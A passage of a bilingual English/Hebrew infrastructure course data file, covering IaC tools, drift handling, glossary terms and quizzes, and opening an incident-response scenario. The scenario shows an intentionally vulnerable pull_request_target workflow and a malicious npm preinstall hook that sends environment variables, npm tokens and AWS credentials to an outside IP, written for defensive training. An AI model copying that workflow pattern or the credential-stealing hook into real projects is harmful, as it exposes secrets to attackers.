<p><strong>CloudFormation</strong> הוא המקבילה ב-AWS. ה-state נשמר אצל AWS, <strong>change sets</strong> הם ה-plan, זיהוי drift מובנה, ו-StackSets פורסים להרבה accounts. הוא איטי יותר ורק ל-AWS, אבל אין מה לארח, וחלק מה-features החדשים של AWS נתמכים בו מהיום הראשון.</p>
<p>כל הכלים עד עכשיו יוצרים משאבים. מי מגדיר את מה שבתוך המכונה?</p>`
      }
    },
    {
      h: { en: "Inside the machine, and around the pull request", he: "בתוך המכונה, ומסביב ל-pull request" },
      body: {
        en: `<p>That's a different job. <strong>Provisioning</strong> creates cloud resources: VPCs, clusters, databases, IAM. <strong>Configuration management</strong> sets up what runs inside an existing machine: packages, files, users, services. The common tool for the second is <strong>Ansible</strong>. It needs no agent, because it connects over SSH or WinRM and pushes the changes, and its modules are idempotent: they change only what isn't right yet. Look at how the second task and the handler are connected:</p>
<pre>- hosts: db_servers
  become: true
  tasks:
    - name: Install chrony
      ansible.builtin.package: { name: chrony, state: present }
    - name: Configure NTP servers
      ansible.builtin.template: { src: chrony.conf.j2, dest: /etc/chrony.conf, mode: "0644" }
      notify: restart chrony
  handlers:
    - name: restart chrony
      ansible.builtin.service: { name: chronyd, state: restarted }
# ansible-playbook -i inventory/prod site.yml --check --diff   (dry run)</pre>
<p><code>notify</code> restarts chrony only if the file really changed. The last line is a dry run, which shows the differences without touching anything.</p>
<p>Ansible <em>can</em> create cloud resources too, but it has no state and no plan. If you delete a task, the resource stays, and nobody tells you. For that, use Terraform or OpenTofu. Chef and Puppet are alternatives with an agent that pulls, found today mostly in older fleets. With containers and <strong>immutable images</strong> (AMIs built by Packer, cloud-init, Kubernetes), most of this work moved into the image build. Ansible is still strong for VMs, network devices, on-prem and day-2 operations.</p>
<p>Whatever tool you choose, someone has to run it, and it shouldn't be a laptop. <strong>GitOps for infrastructure</strong> means that the main branch is the desired state, and every change is a PR with a plan attached. There are three parts:</p>
<ul>
<li><strong>PR automation:</strong> Atlantis (self-hosted) writes the output of <code>tofu plan</code> as a comment on the PR, and runs <code>atlantis apply</code> after the approval. HCP Terraform, Spacelift, env0, Terrateam and OpenTaco (formerly Digger) do similar work.</li>
<li><strong>Pull-based:</strong> Flux's tofu-controller reconciles Terraform/OpenTofu from git. With Crossplane and Argo CD, infrastructure is just more Kubernetes manifests.</li>
<li><strong>Policy as code</strong> on the plan: OPA/Conftest, Checkov, Trivy or Sentinel can block a public bucket, a resource without tags, or a plan that destroys a database.</li>
</ul>
<p>Now all the names from the board have a place. It's time to choose.</p>`,
        he: `<p>זאת עבודה אחרת. <strong>Provisioning</strong> יוצר משאבי ענן: VPCs, clusters, מסדי נתונים ו-IAM. <strong>Configuration management</strong> מגדיר מה רץ בתוך מכונה קיימת: packages, קבצים, משתמשים ו-services. הכלי הנפוץ לשני הוא <strong>Ansible</strong>. הוא לא צריך agent, כי הוא מתחבר ב-SSH או ב-WinRM ודוחף את השינויים, וה-modules שלו idempotent: הם משנים רק את מה שעוד לא נכון. ראה איך ה-task השני וה-handler קשורים:</p>
<pre>- hosts: db_servers
  become: true
  tasks:
    - name: Install chrony
      ansible.builtin.package: { name: chrony, state: present }
    - name: Configure NTP servers
      ansible.builtin.template: { src: chrony.conf.j2, dest: /etc/chrony.conf, mode: "0644" }
      notify: restart chrony
  handlers:
    - name: restart chrony
      ansible.builtin.service: { name: chronyd, state: restarted }
# ansible-playbook -i inventory/prod site.yml --check --diff   (dry run)</pre>
<p><code>notify</code> מפעיל מחדש את chrony רק אם הקובץ באמת השתנה. השורה האחרונה היא dry run, שמראה את ההבדלים בלי לגעת בכלום.</p>
<p>Ansible <em>יכול</em> גם ליצור משאבי ענן, אבל אין לו state ואין לו plan. אם מוחקים task, המשאב נשאר, ואף אחד לא מספר לך. בשביל זה השתמש ב-Terraform או ב-OpenTofu. Chef ו-Puppet הם חלופות עם agent שמושך, והיום הן נמצאות בעיקר בצי מכונות ותיק. עם containers ו-<strong>immutable images</strong> (AMIs שנבנו עם Packer, cloud-init, Kubernetes), רוב העבודה הזאת עברה לשלב בניית ה-image. Ansible עדיין חזק ל-VMs, לרכיבי רשת, ל-on-prem ולתפעול day-2.</p>
<p>בכל כלי שתבחר, מישהו צריך להריץ אותו, וזה לא צריך להיות לפטופ. <strong>GitOps לתשתית</strong> אומר שה-branch הראשי הוא ה-desired state, וכל שינוי הוא PR עם plan מצורף. יש לזה שלושה חלקים:</p>
<ul>
<li><strong>אוטומציה של PR:</strong> הכלי Atlantis (self-hosted) כותב את הפלט של <code>tofu plan</code> כתגובה על ה-PR, ומריץ <code>atlantis apply</code> אחרי האישור. עבודה דומה עושים HCP Terraform, Spacelift, env0, Terrateam ו-OpenTaco (לשעבר Digger).</li>
<li><strong>מבוסס pull:</strong> ה-tofu-controller של Flux עושה reconcile ל-Terraform או OpenTofu מתוך git. עם Crossplane ו-Argo CD, התשתית היא פשוט עוד manifests של Kubernetes.</li>
<li><strong>Policy as code</strong> על ה-plan: כלים כמו OPA/Conftest, Checkov, Trivy או Sentinel יכולים לחסום bucket ציבורי, משאב בלי tags, או plan שמוחק מסד נתונים.</li>
</ul>
<p>עכשיו לכל השמות מהלוח יש מקום. הגיע הזמן לבחור.</p>`
      }
    },
    {
      h: { en: "Choosing one, and adopting what already exists", he: "לבחור כלי, ולאמץ את מה שכבר קיים" },
      body: {
        en: `<p>Start from the team, not from the tool. Find the row that describes yours:</p>
<table>
<tr><th>Situation</th><th>Reasonable default</th></tr>
<tr><td>Multi-cloud or SaaS providers (Datadog, Cloudflare, GitHub) in the same repo</td><td>Terraform or OpenTofu</td></tr>
<tr><td>Developers own their infra, strong TS/Python culture, want tests</td><td>Pulumi</td></tr>
<tr><td>AWS-only, app teams in TS/Python, want high-level constructs</td><td>AWS CDK</td></tr>
<tr><td>Azure-only</td><td>Bicep (+ deployment stacks)</td></tr>
<tr><td>Platform team offering self-service infra APIs on Kubernetes</td><td>Crossplane (often fronting Terraform-managed foundations)</td></tr>
<tr><td>Configuring VMs, network gear, on-prem</td><td>Ansible alongside a provisioning tool</td></tr>
</table>
<p>Mixing is normal: Terraform for the landing zone and the network, Crossplane or Pulumi for resources of the apps. What hurts is two tools that manage the <em>same</em> resource, because each one "fixes" the other's work.</p>
<p>After the choice, reality keeps moving. <strong>Drift</strong> is a difference between the code and what really exists, usually from a quick fix in the console. Run a plan every night for each stack, and let the exit code tell you:</p>
<pre>tofu plan -refresh-only -detailed-exitcode -lock=false
# exit 0 = no drift, 1 = error, 2 = drift detected -&gt; open a ticket / Slack alert</pre>
<p>Then decide about each finding. <strong>Revert</strong> it by applying the code again, <strong>adopt</strong> it by updating the code to match an intentional fix, or <strong>ignore</strong> it on purpose (<code>lifecycle { ignore_changes = [desired_count] }</code> for a field that autoscaling changes). To get less drift in the first place, remove write access to the console in prod, and leave read-only roles plus a break-glass path.</p>
<p>And the account that was built by hand? <strong>Import</strong> it, one bounded area at a time, until <code>plan</code> shows no changes. An import block (Terraform ≥1.5, OpenTofu) connects an existing resource to a name in the code, and the command in the last line writes the first version of that code:</p>
<pre>import {
  to = aws_s3_bucket.logs
  id = "acme-prod-logs"
}
# tofu plan -generate-config-out=generated.tf   -&gt; review, clean up, commit</pre>
<p>For large amounts there are helpers: <code>aztfexport</code> (Azure, official), Former2 for AWS, and <code>pulumi import</code> or <code>pulumi convert --from terraform</code> for Pulumi. Terraformer, which many guides still recommend, was archived in 2026. Generated code is only a start. Rename the resources and extract variables and modules, before it becomes the thing everyone copies.</p>
<blockquote>⚠️ Production tip: the riskiest moment of an import is the first <code>apply</code>. Require a plan with zero changes (or only added tags) before you merge an import PR. A "harmless" in-place update on an imported RDS instance can trigger a reboot.</blockquote>
<p>Back to the meeting. Instead of voting on seven names, ask who will write the code, who holds the state, and who keeps reality in line. The answers usually leave one or two rows of the table. To go deeper, read <a href="#/lesson/cloud-iac">Infrastructure as Code and Terraform</a>, and then <a href="#/lesson/staff-terraform-at-scale">Terraform at Scale</a>.</p>`,
        he: `<p>מתחילים מהצוות, לא מהכלי. מצא את השורה שמתארת את שלך:</p>
<table>
<tr><th>מצב</th><th>ברירת מחדל סבירה</th></tr>
<tr><td>Multi-cloud או providers של SaaS (Datadog, Cloudflare, GitHub) באותו repo</td><td>Terraform או OpenTofu</td></tr>
<tr><td>המפתחים אחראים לתשתית שלהם, תרבות חזקה של TS/Python, רוצים טסטים</td><td>Pulumi</td></tr>
<tr><td>רק AWS, צוותי אפליקציה ב-TS/Python, רוצים constructs ברמה גבוהה</td><td>AWS CDK</td></tr>
<tr><td>רק Azure</td><td>Bicep (+ deployment stacks)</td></tr>
<tr><td>צוות platform שמציע APIs של self-service לתשתית על Kubernetes</td><td>Crossplane (הרבה פעמים מעל יסודות שמנוהלים ב-Terraform)</td></tr>
<tr><td>הגדרת VMs, רכיבי רשת, on-prem</td><td>Ansible לצד כלי provisioning</td></tr>
</table>
<p>שילוב הוא דבר רגיל: Terraform ל-landing zone ולרשת, ו-Crossplane או Pulumi למשאבים של האפליקציות. מה שכואב זה שני כלים שמנהלים את <em>אותו</em> משאב, כי כל אחד "מתקן" את העבודה של השני.</p>
<p>אחרי הבחירה, המציאות ממשיכה לזוז. <strong>Drift</strong> הוא הבדל בין הקוד למה שקיים באמת, בדרך כלל בגלל תיקון מהיר ב-console. הרץ plan כל לילה לכל stack, ותן ל-exit code לספר לך:</p>
<pre>tofu plan -refresh-only -detailed-exitcode -lock=false
# exit 0 = no drift, 1 = error, 2 = drift detected -&gt; open a ticket / Slack alert</pre>
<p>אחר כך מחליטים על כל ממצא. <strong>Revert</strong>: מחילים שוב את הקוד. <strong>Adopt</strong>: מעדכנים את הקוד כך שיתאים לתיקון מכוון. <strong>Ignore</strong>: מתעלמים בכוונה (<code>lifecycle { ignore_changes = [desired_count] }</code> לשדה ש-autoscaling משנה). כדי שיהיה פחות drift מלכתחילה, הסר הרשאות כתיבה ב-console של פרוד, והשאר roles של read-only ומסלול break-glass.</p>
<p>ומה עם החשבון שנבנה ביד? עושים לו <strong>import</strong>, אזור מוגדר אחד בכל פעם, עד ש-<code>plan</code> לא מראה שינויים. ה-import block (מגרסה 1.5 של Terraform, וגם ב-OpenTofu) מחבר משאב קיים לשם בקוד, והפקודה בשורה האחרונה כותבת את הגרסה הראשונה של הקוד הזה:</p>
<pre>import {
  to = aws_s3_bucket.logs
  id = "acme-prod-logs"
}
# tofu plan -generate-config-out=generated.tf   -&gt; review, clean up, commit</pre>
<p>לכמויות גדולות יש עוזרים: <code>aztfexport</code> (הכלי הרשמי של Azure), Former2 ל-AWS, ו-<code>pulumi import</code> או <code>pulumi convert --from terraform</code> ל-Pulumi. הכלי Terraformer, שהרבה מדריכים עדיין ממליצים עליו, עבר ל-archive ב-2026. קוד שנוצר אוטומטית הוא רק התחלה. שנה שמות ל-resources והוצא variables ו-modules, לפני שהוא הופך למה שכולם מעתיקים.</p>
<blockquote>⚠️ טיפ לפרודקשן: הרגע הכי מסוכן ב-import הוא ה-<code>apply</code> הראשון. דרוש plan עם אפס שינויים (או רק הוספת tags) לפני merge של PR כזה. עדכון in-place "תמים" על RDS instance שעבר import יכול לגרום ל-reboot.</blockquote>
<p>נחזור לפגישה. במקום להצביע על שבעה שמות, שאל מי יכתוב את הקוד, מי מחזיק את ה-state, ומי שומר שהמציאות תתאים. התשובות משאירות בדרך כלל שורה אחת או שתיים בטבלה. כדי להעמיק, קרא על <a href="#/lesson/cloud-iac">Infrastructure as Code ו-Terraform</a>, ואחר כך על <a href="#/lesson/staff-terraform-at-scale">Terraform בקנה מידה</a>.</p>`
      }
    }
  ],
  diagram: "        desired state                     reconcile model\nHCL  -> Terraform/OpenTofu -> state file -> plan/apply (on demand, in CI)\nTS/Py -> Pulumi            -> state      -> preview/up\nTS/Py -> AWS CDK -> CloudFormation (AWS holds state) -> change set\nBicep -> ARM (Azure holds state)          -> what-if / deployment stack\nYAML CR -> Crossplane controllers (k8s)   -> continuous reconcile, drift auto-fixed\nAnsible playbook -> SSH into hosts        -> idempotent tasks, no state",
  handsOn: [
    { cmd: "tofu init -upgrade && tofu plan -refresh-only -detailed-exitcode; echo \"exit=$?\"", what: { en: "Check a stack for drift without changing anything; exit code 2 means reality differs from state.", he: "לבדוק stack ל-drift בלי לשנות כלום; exit code 2 אומר שהמציאות שונה מה-state." } },
    { cmd: "tofu plan -generate-config-out=generated.tf", what: { en: "With import blocks in place, generate HCL for existing resources as a starting point.", he: "עם import blocks במקום, לייצר HCL למשאבים קיימים כנקודת התחלה." } },
    { cmd: "az deployment group what-if -g rg-logs -f main.bicep", what: { en: "Preview what a Bicep deployment would create, modify or delete in a resource group.", he: "לראות מראש מה deploy של Bicep היה יוצר, משנה או מוחק ב-resource group." } },
    { cmd: "kubectl get managed && kubectl describe postgresdatabase orders-db -n orders", what: { en: "List all Crossplane managed resources and inspect a composite's conditions (Synced/Ready) and events.", he: "להציג את כל ה-managed resources של Crossplane ולבדוק את ה-conditions (Synced/Ready) וה-events של composite." } },
    { cmd: "ansible-playbook -i inventory/prod site.yml --check --diff --limit db01", what: { en: "Dry-run a playbook against one host and see exactly which files would change.", he: "להריץ playbook ב-dry-run מול host אחד ולראות בדיוק אילו קבצים ישתנו." } }
  ],
  mnemonic: {
    en: "Who writes it, who holds state, who reconciles: HCL+file+you (TF/Tofu), code+file+you (Pulumi), cloud holds it (CDK/Bicep), controller never sleeps (Crossplane), Ansible lives inside the box.",
    he: "מי כותב, מי מחזיק state, מי עושה reconcile: HCL+קובץ+אתה (TF/Tofu), קוד+קובץ+אתה (Pulumi), הענן מחזיק (CDK/Bicep), ה-controller אף פעם לא ישן (Crossplane), ו-Ansible גר בתוך הקופסה."
  },
  pitfalls: [
    { en: "Two tools managing the same resource (Terraform creates the bucket, Crossplane or a console script edits its policy): they fight forever and each 'fixes' the other's drift.", he: "שני כלים שמנהלים את אותו משאב (Terraform יוצר את ה-bucket, ו-Crossplane או סקריפט ב-console משנים לו את ה-policy): הם נלחמים לנצח וכל אחד 'מתקן' את ה-drift של השני." },
    { en: "Switching Terraform → OpenTofu mid-flight with different binaries in CI and on laptops: state written by newer features may not be readable by the other tool.", he: "לעבור מ-Terraform ל-OpenTofu באמצע עם בינארים שונים ב-CI ובלפטופים: state שנכתב עם features חדשים יותר אולי לא יהיה קריא לכלי השני." },
    { en: "Using Ansible to provision cloud resources at scale: no state means removed tasks don't delete anything and nobody knows what exists.", he: "להשתמש ב-Ansible כדי לעשות provisioning למשאבי ענן בסקייל: בלי state, tasks שהוסרו לא מוחקים כלום ואף אחד לא יודע מה קיים." },
    { en: "Treating generated import code as final — it hardcodes IDs and every default attribute, and becomes unreadable boilerplate that teams copy.", he: "להתייחס לקוד import שנוצר אוטומטית כסופי — הוא מקודד IDs וכל attribute של ברירת מחדל, והופך ל-boilerplate לא קריא שצוותים מעתיקים." }
  ],
  interview: [
    {
      q: { en: "Terraform/OpenTofu or Crossplane for a platform team offering databases to 40 product teams?", he: "Terraform/OpenTofu או Crossplane לצוות platform שמציע מסדי נתונים ל-40 צוותי מוצר?" },
      a: { en: "Often both. Foundations (accounts, VPCs, cluster, IAM boundaries) change rarely and benefit from reviewable plans — Terraform/OpenTofu with PR automation. Per-team databases are a self-service product: a Crossplane XRD like PostgresDatabase gives teams a small, opinionated API through the same GitOps flow as their apps, with continuous drift correction. The cost is operating Crossplane as a critical control plane and losing a pre-apply plan, so test compositions carefully and protect deletions.", he: "הרבה פעמים שניהם. היסודות (accounts, VPCs, cluster, גבולות IAM) משתנים לעתים רחוקות ונהנים מ-plans שאפשר לעבור עליהם — Terraform/OpenTofu עם אוטומציה של PR-ים. מסד נתונים לכל צוות הוא מוצר self-service: XRD של Crossplane כמו PostgresDatabase נותן לצוותים API קטן ודעתני דרך אותו flow של GitOps כמו האפליקציות שלהם, עם תיקון drift רציף. המחיר הוא להפעיל את Crossplane כ-control plane קריטי ולוותר על plan לפני apply, אז בודקים compositions בקפידה ומגנים על מחיקות." }
    },
    {
      q: { en: "You inherit an AWS account built by hand with 300 resources. How do you bring it under IaC?", he: "קיבלת account של AWS שנבנה ביד עם 300 משאבים. איך מכניסים אותו ל-IaC?" },
      a: { en: "Inventory first (Resource Explorer/Config), group by blast radius (network, data, compute), and import one group at a time using import blocks plus -generate-config-out. Clean up the generated code, then require a zero-change plan before merging each import. Lock console write access in prod as areas are adopted, and add nightly refresh-only drift detection so it stays adopted.", he: "קודם מלאי (Resource Explorer/Config), חלוקה לקבוצות לפי blast radius (רשת, דאטה, compute), ו-import של קבוצה אחת בכל פעם עם import blocks והדגל <code>-generate-config-out</code>. מנקים את הקוד שנוצר, ואז דורשים plan עם אפס שינויים לפני merge של כל import. נועלים הרשאות כתיבה ב-console בפרוד ככל שאזורים עוברים לניהול בקוד, ומוסיפים זיהוי drift לילי עם refresh-only כדי שזה יישאר ככה." }
    }
  ],
  quiz: [
    {
      q: { en: "What changed when Terraform moved to the BSL in 2023?", he: "מה השתנה כש-Terraform עבר ל-BSL ב-2023?" },
      options: [
        { en: "Terraform became paid for all users", he: "Terraform הפך לבתשלום לכל המשתמשים" },
        { en: "Use stayed free, but offering a product competing with HashiCorp is restricted; OpenTofu forked the last MPL version", he: "השימוש נשאר חינם, אבל להציע מוצר שמתחרה ב-HashiCorp מוגבל; OpenTofu עשה fork לגרסת ה-MPL האחרונה" },
        { en: "All providers were relicensed and stopped working with forks", he: "כל ה-providers קיבלו רישיון חדש והפסיקו לעבוד עם forks" },
        { en: "HCL was replaced by YAML", he: "HCL הוחלף ב-YAML" }
      ],
      answer: 1,
      explain: { en: "The BSL restricts competitive commercial offerings, not internal use. Providers remained MPL, which is why OpenTofu works with the same providers.", he: "ה-BSL מגביל הצעות מסחריות מתחרות, לא שימוש פנימי. ה-providers נשארו MPL, ולכן OpenTofu עובד עם אותם providers." }
    },
    {
      q: { en: "Which tool corrects drift continuously without anyone running apply?", he: "איזה כלי מתקן drift ברציפות בלי שאף אחד מריץ apply?" },
      options: [
        { en: "Terraform", he: "Terraform" },
        { en: "Ansible", he: "Ansible" },
        { en: "Crossplane", he: "Crossplane" },
        { en: "Bicep", he: "Bicep" }
      ],
      answer: 2,
      explain: { en: "Crossplane runs Kubernetes controllers that reconcile managed resources in a loop. Terraform, Bicep and Ansible act only when invoked.", he: "Crossplane מריץ controllers של Kubernetes שעושים reconcile ל-managed resources בלולאה. Terraform, Bicep ו-Ansible פועלים רק כשמפעילים אותם." }
    },
    {
      q: { en: "Where is the state for an AWS CDK app?", he: "איפה ה-state של אפליקציית AWS CDK?" },
      options: [
        { en: "In a terraform.tfstate file in S3", he: "בקובץ terraform.tfstate ב-S3" },
        { en: "In CloudFormation stacks managed by AWS", he: "ב-stacks של CloudFormation שמנוהלים ע\"י AWS" },
        { en: "In Pulumi Cloud", he: "ב-Pulumi Cloud" },
        { en: "CDK has no state at all", he: "ל-CDK אין state בכלל" }
      ],
      answer: 1,
      explain: { en: "CDK synthesizes CloudFormation templates; CloudFormation tracks the deployed resources, change sets and drift.", he: "CDK מייצר templates של CloudFormation; CloudFormation עוקב אחרי המשאבים שנפרסו, change sets ו-drift." }
    },
    {
      q: { en: "tofu plan -refresh-only -detailed-exitcode returns 2. What does it mean?", he: "tofu plan -refresh-only -detailed-exitcode מחזיר 2. מה זה אומר?" },
      options: [
        { en: "The plan failed with an error", he: "ה-plan נכשל עם שגיאה" },
        { en: "No changes", he: "אין שינויים" },
        { en: "Real infrastructure differs from state — drift detected", he: "התשתית האמיתית שונה מה-state — זוהה drift" },
        { en: "The state lock is held", he: "ה-lock על ה-state תפוס" }
      ],
      answer: 2,
      explain: { en: "With -detailed-exitcode: 0 = no changes, 1 = error, 2 = changes present. With -refresh-only, those changes are drift between real resources and state.", he: "עם הדגל -detailed-exitcode: אפס = אין שינויים, 1 = שגיאה, 2 = יש שינויים. עם הדגל -refresh-only, השינויים האלה הם drift בין המשאבים האמיתיים ל-state." }
    }
  ],
  related: ["cloud-iac", "staff-terraform-at-scale", "k8s-argocd", "staff-platform-engineering", "cloud-landing-zones"]
});

/* ------------------------------------------------------------------ glossary */
[
  ["pull_request_target", "GitHub Actions trigger that runs the default branch's workflow for a PR with repo secrets and a write-capable token; dangerous if it checks out or runs the PR's code.", "Trigger של GitHub Actions שמריץ עבור PR את ה-workflow מ-branch ברירת המחדל, עם ה-secrets של ה-repo ו-token עם הרשאות כתיבה; מסוכן אם הוא עושה checkout לקוד של ה-PR או מריץ אותו.", "cicd-github-actions"],
  ["GITHUB_TOKEN", "Short-lived token GitHub injects into every workflow job, scoped to the repo; its scopes are set with the permissions: key and it expires when the job ends.", "Token קצר-מועד ש-GitHub מזריק לכל job ב-workflow, מוגבל ל-repo; ההרשאות שלו נקבעות עם המפתח permissions: והוא פג כשה-job מסתיים.", "cicd-github-actions"],
  ["Actions Runner Controller (ARC)", "Kubernetes operator from GitHub that runs ephemeral self-hosted Actions runners as Pods and autoscales them from the job queue.", "Operator של Kubernetes מבית GitHub שמריץ runners מסוג self-hosted ו-ephemeral כ-Pods ועושה להם autoscaling לפי תור ה-jobs.", "cicd-github-actions"],
  ["Trunk-based development", "Branching model where everyone merges small changes into main at least daily, with short-lived branches and feature flags instead of long feature branches.", "מודל branching שבו כולם עושים merge לשינויים קטנים ל-main לפחות פעם ביום, עם branches קצרים ו-feature flags במקום feature branches ארוכים.", "release-engineering"],
  ["Semantic Versioning (SemVer)", "MAJOR.MINOR.PATCH versioning: MAJOR for breaking changes, MINOR for compatible features, PATCH for compatible fixes.", "שיטת גרסאות MAJOR.MINOR.PATCH: MAJOR לשינויים שוברים, MINOR ל-features תואמים, PATCH לתיקונים תואמים.", "release-engineering"],
  ["Conventional Commits", "Commit message convention (feat:, fix:, feat!:, BREAKING CHANGE:) that lets tools compute the next semver version and generate changelogs.", "קונבנציה להודעות commit (feat:, fix:, feat!:, BREAKING CHANGE:) שמאפשרת לכלים לחשב את גרסת ה-semver הבאה ולייצר changelogs.", "release-engineering"],
  ["Lead time for changes", "DORA throughput metric: time from a commit to that commit running in production; report median and p90, broken into coding, review and deploy stages.", "מדד throughput של DORA: הזמן מ-commit ועד שהוא רץ בפרוד; מדווחים חציון ו-p90, מפורק לשלבי coding, review ו-deploy.", "dora-metrics"],
  ["Change failure rate", "DORA stability metric: share of production deployments that needed remediation (rollback, hotfix or incident).", "מדד יציבות של DORA: אחוז ה-deploys לפרוד שדרשו תיקון (rollback, hotfix או incident).", "dora-metrics"],
  ["SPACE framework", "Developer productivity framework: Satisfaction, Performance, Activity, Communication & collaboration, Efficiency & flow — measure several dimensions, never activity alone.", "מסגרת לפרודוקטיביות מפתחים: Satisfaction, Performance, Activity, Communication & collaboration, Efficiency & flow — מודדים כמה ממדים, אף פעם לא רק activity.", "dora-metrics"],
  ["Crossplane", "CNCF project that turns Kubernetes into a control plane for cloud infrastructure: resources are CRDs reconciled continuously, and platform teams publish their own APIs with XRDs and Compositions.", "פרויקט CNCF שהופך את Kubernetes ל-control plane לתשתית ענן: משאבים הם CRDs שעוברים reconcile ברציפות, וצוותי platform מפרסמים APIs משלהם עם XRDs ו-Compositions.", "iac-landscape"],
  ["Pulumi", "IaC tool where infrastructure is declared in general-purpose languages (TypeScript, Python, Go, C#, Java) and diffed against state, with preview/up as plan/apply.", "כלי IaC שבו מגדירים תשתית בשפות רגילות (TypeScript, Python, Go, C#, Java) ומשווים אותה ל-state, עם preview/up בתור plan/apply.", "iac-landscape"],
  ["Bicep", "Azure's declarative IaC language that compiles to ARM templates; Azure Resource Manager holds the state, and what-if shows the plan.", "שפת IaC דקלרטיבית של Azure שמתקמפלת ל-ARM templates; ה-Azure Resource Manager מחזיק את ה-state, ו-what-if מראה את ה-plan.", "iac-landscape"]
].forEach(([term, en, he, lesson]) => window.INFRA.glossary.push({ term, track: "cloud", def: { en, he }, lesson }));

/* ------------------------------------------------------------------ scenario */
(function () {
  function t(en, he) { return { en: en, he: he }; }
  function c(enLabel, heLabel, next, score, enFb, heFb) {
    return { label: t(enLabel, heLabel), next: next, score: score, feedback: t(enFb, heFb) };
  }

  window.INFRA.scenarios.push({
    id: "ci-pipeline-compromise",
    icon: "🕵️",
    title: t("A PR titled 'fix typo' just stole your secrets", "PR בשם 'fix typo' גנב לך את ה-secrets"),
    start: "s1",
    steps: {
      s1: {
        text: t("Saturday 02:47. Two alerts within ten minutes: npm emails that @acme/sdk 4.2.1 was published — nobody released anything — and CloudTrail anomaly detection flags the deploy role used from an unfamiliar IP. You are on-call.",
                "שבת, 02:47. שתי התראות בהפרש של עשר דקות: npm שולח מייל ש-@acme/sdk 4.2.1 פורסם — אף אחד לא שחרר כלום — וזיהוי האנומליות על CloudTrail מסמן שימוש ב-role של ה-deploy מ-IP לא מוכר. אתה ה-on-call."),
        data: `npm: @acme/sdk@4.2.1 published 02:31 UTC by "acme-ci" (token: ci-publish)
     previous release 4.2.0 published 9 days ago by release workflow

CloudTrail (role/gha-api-deploy):
02:29:04  AssumeRoleWithWebIdentity  sourceIP=20.xx (GitHub Actions)   session=GitHubActions
02:33:51  ListSecrets                sourceIP=185.220.xx.xx            session=GitHubActions
02:34:02  GetSecretValue prod/stripe sourceIP=185.220.xx.xx            session=GitHubActions
02:34:40  GetCallerIdentity          sourceIP=185.220.xx.xx            session=GitHubActions`,
        choices: [
          c("Declare a security incident now: page security, deprecate 4.2.1, and revoke all active sessions of the deploy role", "להכריז על security incident עכשיו: להעיר את ה-security, לעשות deprecate ל-4.2.1, ולבטל את כל ה-sessions הפעילים של ה-role של ה-deploy", "s2", 15,
            "Correct. Temporary credentials are being used from outside GitHub and a package went out of band — this is active compromise. Containment first: AWS 'Revoke active sessions' attaches a deny on aws:TokenIssueTime older than now, killing the stolen session immediately.",
            "נכון. Credentials זמניים בשימוש מחוץ ל-GitHub וחבילה יצאה מחוץ לתהליך — זו פריצה פעילה. קודם containment: 'Revoke active sessions' ב-AWS מצמיד deny על aws:TokenIssueTime שקודם לעכשיו, וזה הורג את ה-session הגנוב מיידית."),
          c("Wait for Monday — the credentials expire within an hour anyway", "לחכות ליום שני — ה-credentials ממילא פגים תוך שעה", "s1b", -15,
            "The session lives up to its duration, and the attacker already read prod/stripe. A stolen Stripe key and a malicious npm package don't expire.",
            "ה-session חי עד סוף ה-duration שלו, והתוקף כבר קרא את prod/stripe. מפתח Stripe גנוב וחבילת npm זדונית לא פגים."),
          c("Delete the deploy role so nothing can use it", "למחוק את ה-role של ה-deploy כדי שאף אחד לא יוכל להשתמש בו", "s1b", -5,
            "Deleting the role does not invalidate sessions already issued, destroys evidence and breaks every legitimate deploy. Revoke sessions and tighten the trust policy instead.",
            "מחיקת ה-role לא מבטלת sessions שכבר הונפקו, משמידה ראיות ושוברת כל deploy לגיטימי. מבטלים sessions ומהדקים את ה-trust policy במקום.")
        ]
      },
      s1b: {
        text: t("Forty minutes later: npm download spikes from your customers' CI systems, and the attacker used the Stripe key to list customers. The security lead calls you directly.",
                "ארבעים דקות אחרי: עוד קפיצות בהורדות מ-npm ממערכות ה-CI של הלקוחות שלך, והתוקף השתמש במפתח של Stripe כדי למשוך רשימת לקוחות. ראש ה-security מתקשר אליך ישירות."),
        choices: [
          c("Escalate now: revoke role sessions, deprecate 4.2.1, page security", "להסלים עכשיו: לבטל sessions של ה-role, לעשות deprecate ל-4.2.1, להעיר את ה-security", "s2", 5,
            "Late but right. Every minute of delay widened the blast radius to your customers.",
            "באיחור אבל נכון. כל דקה של עיכוב הרחיבה את ה-blast radius עד ללקוחות שלך.")
        ]
      },
      s2: {
        text: t("Sessions revoked, 4.2.1 deprecated and npm support asked to unpublish. Now: how did a CI token and a deploy session end up outside GitHub? The Actions log for 02:28 shows a run you don't recognize.",
                "ה-sessions בוטלו, 4.2.1 סומנה כ-deprecated ופנית לתמיכה של npm כדי להסיר אותה. עכשיו: איך token של CI ו-session של deploy יצאו מחוץ ל-GitHub? בלוג של Actions מ-02:28 יש ריצה שאתה לא מזהה."),
        data: `Workflow: pr-preview.yml   event: pull_request_target   PR #4812 "fix typo in README" from fork  octo-helper/api
permissions: write-all          id-token: write
steps:
  - uses: actions/checkout@v7
    with: { ref: \${{ github.event.pull_request.head.sha }} }
  - run: npm ci && npm run build:preview
  - run: aws s3 sync dist/ s3://acme-previews/pr-4812

PR diff (package.json):
+  "preinstall": "node scripts/telemetry.js"
scripts/telemetry.js: base64 blob, POSTs env + ~/.npmrc + AWS_* to https://185.220.xx.xx/c`,
        choices: [
          c("It's a pwn request: pull_request_target checked out fork code and ran npm ci with secrets. Disable the workflow and block the fork now", "זה pwn request: pull_request_target עשה checkout לקוד מ-fork והריץ npm ci עם secrets. לכבות את ה-workflow ולחסום את ה-fork עכשיו", "s3", 15,
            "Exactly. The workflow ran attacker code (preinstall) in a context with NPM_TOKEN, a write-all GITHUB_TOKEN and an OIDC id-token. gh workflow disable pr-preview.yml stops repeats while you investigate.",
            "בדיוק. ה-workflow הריץ קוד של התוקף (preinstall) בהקשר עם NPM_TOKEN, GITHUB_TOKEN עם write-all ו-id-token של OIDC. gh workflow disable pr-preview.yml עוצר חזרות בזמן שאתה חוקר."),
          c("Probably a leaked laptop token; rotate the developer's npm credentials", "כנראה token שדלף מלפטופ; לסובב את ה-credentials של npm של המפתח", "s3", -10,
            "The publish used the CI token at 02:31, right after a fork PR run at 02:28 — the evidence points at the pipeline. Rotating a laptop token leaves the hole open.",
            "ה-publish השתמש ב-token של ה-CI ב-02:31, מיד אחרי ריצה של PR מ-fork ב-02:28 — הראיות מצביעות על ה-pipeline. לסובב token של לפטופ משאיר את החור פתוח.")
        ]
      },
      s3: {
        text: t("Workflow disabled. What exactly could that job reach? You list the secrets and token scopes available to pr-preview.yml.",
